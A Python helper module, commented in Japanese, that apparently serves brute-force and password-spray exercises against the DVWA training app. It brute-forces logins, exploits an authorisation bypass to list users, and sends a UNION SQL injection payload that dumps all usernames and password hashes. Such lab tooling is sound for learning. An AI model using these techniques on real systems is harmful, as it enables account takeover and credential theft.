"""
brute_force.py と enumerate_and_spray.py で共有する、DVWA操作用の小さなヘルパー。

標準ライブラリのみを使用しています。
"""

import http.cookiejar
import json
import re
import urllib.parse
import urllib.request

TOKEN_RE = re.compile(r"name='user_token' value='([0-9a-f]+)'")
SQLI_ROW_RE = re.compile(r"First name: (.*?)<br />Surname: (.*?)</pre>")


class DvwaClient:
    def __init__(self, base_url):
        self.base_url = base_url
        cookie_jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(cookie_jar)
        )

    def _get(self, path):
        with self.opener.open(f"{self.base_url}{path}") as res:
            return res.read().decode()

    def _post(self, path, fields):
        data = urllib.parse.urlencode(fields).encode()
        with self.opener.open(f"{self.base_url}{path}", data=data) as res:
            return res.read().decode()

    def _fetch_token(self, path):
        body = self._get(path)
        match = TOKEN_RE.search(body)
        if not match:
            raise RuntimeError(f"CSRFトークンが取得できませんでした: {path}")
        return match.group(1)

    def login(self, username, password):
        token = self._fetch_token("/login.php")
        self._post(
            "/login.php",
            {
                "username": username,
                "password": password,
                "Login": "Login",
                "user_token": token,
            },
        )

    def set_security_level(self, level="low"):
        # このスクリプトのセッションは、ブラウザで設定したSecurity Levelとは別物なので、
        # ここでも明示的に設定する(未設定だとデフォルトの Impossible のまま)。
        token = self._fetch_token("/security.php")
        self._post(
            "/security.php",
            {"security": level, "seclev_submit": "Submit", "user_token": token},
        )

    def try_brute_login(self, username, password):
        query = urllib.parse.urlencode(
            {"username": username, "password": password, "Login": "Login"}
        )
        body = self._get(f"/vulnerabilities/brute/index.php?{query}")
        return "incorrect" not in body

    def get_user_directory(self):
        """
        Authorisation Bypass (vulnerabilities/authbypass) 脆弱性を突いて、
        本来はadmin専用のはずのユーザー一覧APIを、権限チェック無しに呼び出す。
        """
        body = self._get("/vulnerabilities/authbypass/get_user_data.php")
        return json.loads(body)

    def dump_users_via_sqli(self):
        """
        SQL Injection (vulnerabilities/sqli) の UNION SELECT で、
        本来は first_name/last_name しか返ってこないはずのクエリに
        user/password列を割り込ませ、全ユーザーのログインIDと
        パスワードのMD5ハッシュを直接ダンプする。
        """
        payload = "%' UNION SELECT user, password FROM users#"
        query = urllib.parse.urlencode({"id": payload, "Submit": "Submit"})
        body = self._get(f"/vulnerabilities/sqli/?{query}")
        return SQLI_ROW_RE.findall(body)
